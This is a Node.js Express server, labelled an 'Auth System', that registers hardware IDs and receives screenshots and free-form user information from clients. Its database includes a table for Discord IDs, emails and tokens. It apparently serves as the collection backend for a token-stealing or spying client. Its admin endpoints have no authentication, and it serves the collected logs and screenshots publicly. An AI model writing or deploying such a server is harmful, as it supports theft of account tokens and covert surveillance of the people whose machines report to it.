const express = require('express');
const multer = require('multer');
const cors = require('cors');
const fs = require('fs');
const path = require('path');
const sqlite3 = require('sqlite3').verbose();
const bcrypt = require('bcryptjs');

const app = express();
const PORT = 3000;

// Middleware
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));

// Servir arquivos estáticos
app.use('/screenshots', express.static('screenshots'));
app.use('/logs', express.static('logs'));

// Configuração do banco de dados
const db = new sqlite3.Database('./auth.db');

// Inicializar tabelas
db.serialize(() => {
    db.run(`CREATE TABLE IF NOT EXISTS authorized_hwids (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        hwid TEXT UNIQUE,
        username TEXT,
        computer_name TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
        is_active BOOLEAN DEFAULT 1
    )`);

    db.run(`CREATE TABLE IF NOT EXISTS user_info (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        hwid TEXT,
        user_data TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )`);

    db.run(`CREATE TABLE IF NOT EXISTS screenshots (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        hwid TEXT,
        filename TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )`);

    db.run(`CREATE TABLE IF NOT EXISTS discord_accounts (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        hwid TEXT,
        discord_id TEXT,
        username TEXT,
        email TEXT,
        token TEXT,
        created_at DATETIME DEFAULT CURRENT_TIMESTAMP
    )`);
});

// Configuração do multer para screenshots
const storage = multer.diskStorage({
    destination: (req, file, cb) => {
        const dir = 'screenshots';
        if (!fs.existsSync(dir)) {
            fs.mkdirSync(dir);
        }
        cb(null, dir);
    },
    filename: (req, file, cb) => {
        const hwid = req.body.hwid || 'unknown';
        const timestamp = Date.now();
        cb(null, `${hwid}_${timestamp}.png`);
    }
});

const upload = multer({ storage: storage });

// Rotas da API

// Verificar autenticação
app.get('/api/status/:hwid', (req, res) => {
    const hwid = req.params.hwid;
    
    db.get(
        'SELECT * FROM authorized_hwids WHERE hwid = ? AND is_active = 1',
        [hwid],
        (err, row) => {
            if (err) {
                return res.status(500).json({ error: 'Database error' });
            }

            if (row) {
                res.json({
                    found: true,
                    status: "autorizado",
                    owner: true
                });
            } else {
                res.json({
                    found: false,
                    status: "nao_autorizado", 
                    owner: false
                });
            }
        }
    );
});

// Receber informações do usuário
app.post('/api/send-info', (req, res) => {
    const { hwid, info } = req.body;
    
    if (!hwid || !info) {
        return res.status(400).json({ error: 'HWID and info are required' });
    }

    // Salvar no banco de dados
    db.run(
        'INSERT INTO user_info (hwid, user_data) VALUES (?, ?)',
        [hwid, info],
        function(err) {
            if (err) {
                console.error('Database error:', err);
                return res.status(500).json({ error: 'Failed to save user info' });
            }

            // Log do arquivo
            const logEntry = `${new Date().toISOString()} - HWID: ${hwid}\nInfo: ${info}\n---\n`;
            fs.appendFileSync('logs/user_info.log', logEntry);

            res.json({ success: true, message: 'Info received successfully' });
        }
    );
});

// Receber screenshot
app.post('/api/send-screenshot', upload.single('screenshot'), (req, res) => {
    const hwid = req.body.hwid;
    
    if (!hwid) {
        return res.status(400).json({ error: 'HWID is required' });
    }

    if (!req.file) {
        return res.status(400).json({ error: 'No screenshot file received' });
    }

    // Salvar no banco de dados
    db.run(
        'INSERT INTO screenshots (hwid, filename) VALUES (?, ?)',
        [hwid, req.file.filename],
        function(err) {
            if (err) {
                console.error('Database error:', err);
            }

            // Log
            const logEntry = `${new Date().toISOString()} - HWID: ${hwid} - Screenshot: ${req.file.filename}\n`;
            fs.appendFileSync('logs/screenshots.log', logEntry);

            res.json({ 
                success: true, 
                message: 'Screenshot received successfully',
                filename: req.file.filename
            });
        }
    );
});

// Admin: Adicionar HWID autorizado
app.post('/api/admin/authorize', (req, res) => {
    const { hwid, username, computer_name } = req.body;
    
    if (!hwid) {
        return res.status(400).json({ error: 'HWID is required' });
    }

    db.run(
        'INSERT OR REPLACE INTO authorized_hwids (hwid, username, computer_name) VALUES (?, ?, ?)',
        [hwid, username || '', computer_name || ''],
        function(err) {
            if (err) {
                return res.status(500).json({ error: 'Failed to authorize HWID' });
            }

            res.json({ 
                success: true, 
                message: `HWID ${hwid} authorized successfully` 
            });
        }
    );
});

// Admin: Listar HWIDs autorizados
app.get('/api/admin/authorized', (req, res) => {
    db.all(
        'SELECT * FROM authorized_hwids ORDER BY created_at DESC',
        (err, rows) => {
            if (err) {
                return res.status(500).json({ error: 'Database error' });
            }
            res.json(rows);
        }
    );
});

// Admin: Remover HWID
app.delete('/api/admin/authorize/:hwid', (req, res) => {
    const hwid = req.params.hwid;
    
    db.run(
        'DELETE FROM authorized_hwids WHERE hwid = ?',
        [hwid],
        function(err) {
            if (err) {
                return res.status(500).json({ error: 'Database error' });
            }

            res.json({ 
                success: true, 
                message: `HWID ${hwid} removed successfully` 
            });
        }
    );
});

// Admin: Ver informações coletadas
app.get('/api/admin/info/:hwid', (req, res) => {
    const hwid = req.params.hwid;
    
    db.all(
        'SELECT * FROM user_info WHERE hwid = ? ORDER BY created_at DESC',
        [hwid],
        (err, rows) => {
            if (err) {
                return res.status(500).json({ error: 'Database error' });
            }
            res.json(rows);
        }
    );
});

// Admin: Listar screenshots
app.get('/api/admin/screenshots', (req, res) => {
    db.all(
        'SELECT * FROM screenshots ORDER BY created_at DESC',
        (err, rows) => {
            if (err) {
                return res.status(500).json({ error: 'Database error' });
            }
            res.json(rows);
        }
    );
});

// Interface web simples para administração
app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'admin.html'));
});

app.listen(PORT, '0.0.0.0', () => {
    console.log(`✅ Auth System running on port ${PORT}`);
    console.log(`📊 Admin interface: http://YOUR_VPS_IP:${PORT}/admin`);
});